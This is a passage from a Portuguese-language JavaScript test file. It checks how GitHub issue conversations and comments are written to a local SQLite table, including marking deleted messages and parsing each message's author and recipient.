    assert.equal(db.prepare('SELECT count(*) AS n FROM _conversas WHERE apagado_em IS NULL').get().n, 3,
      'o que veio no pedaço anterior não é apagado pelo último')

    // volta 2: a mensagem 2 sumiu do GitHub — a lista de ids é que diz isso, e aí sim ela é marcada
    const depois = { ...ponte, agora: AGORA + min(1) }
    gravarConversas(db, depois, { canais: [canal({ completo: false, mensagens: [m(1)] })] })
    gravarConversas(db, depois, { canais: [canal({ completo: true, ids: ['1', '3'], mensagens: [m(3)] })] })
    assert.deepEqual(db.prepare('SELECT id FROM _conversas WHERE apagado_em IS NOT NULL').all().map((l) => l.id), ['2'])
  })
})

// ── 5. o retrato que a vigia manda ───────────────────────────────────────────────────────────────────

test('RETRATO: a vigia manda canal e mensagens já resolvidos, sem levar o texto para o registro', () => {
  const issues = [
    { numero: 11, url: 'u11', titulo: 'Conversa', corpo: 'Rick · abri o canal', fechada: false, etiquetas: ['conversa'], completo: true,
      comentarios: [{ id: 501, corpo: 'Trama · para: Omni\nvai', em: AGORA, app: 'chatgpt-codex-connector' }] },
    { numero: 7, url: 'u7', titulo: 'Demanda', corpo: 'arruma', fechada: false, etiquetas: ['demanda'], completo: false, comentarios: [] }
  ]
  assert.deepEqual(canaisParaGravar(issues), [
    { issue: 11, tipo: 'conversa', titulo: 'Conversa', url: 'u11', autor: 'Rick', fechada: false, completo: true,
      mensagens: [{ id: '501', autor: 'Trama', para: ['Omni'], texto: 'Trama · para: Omni\nvai', em: AGORA }] },
    { issue: 7, tipo: 'demanda', titulo: 'Demanda', url: 'u7', autor: null, fechada: false, completo: false, mensagens: [] }
  ])
})
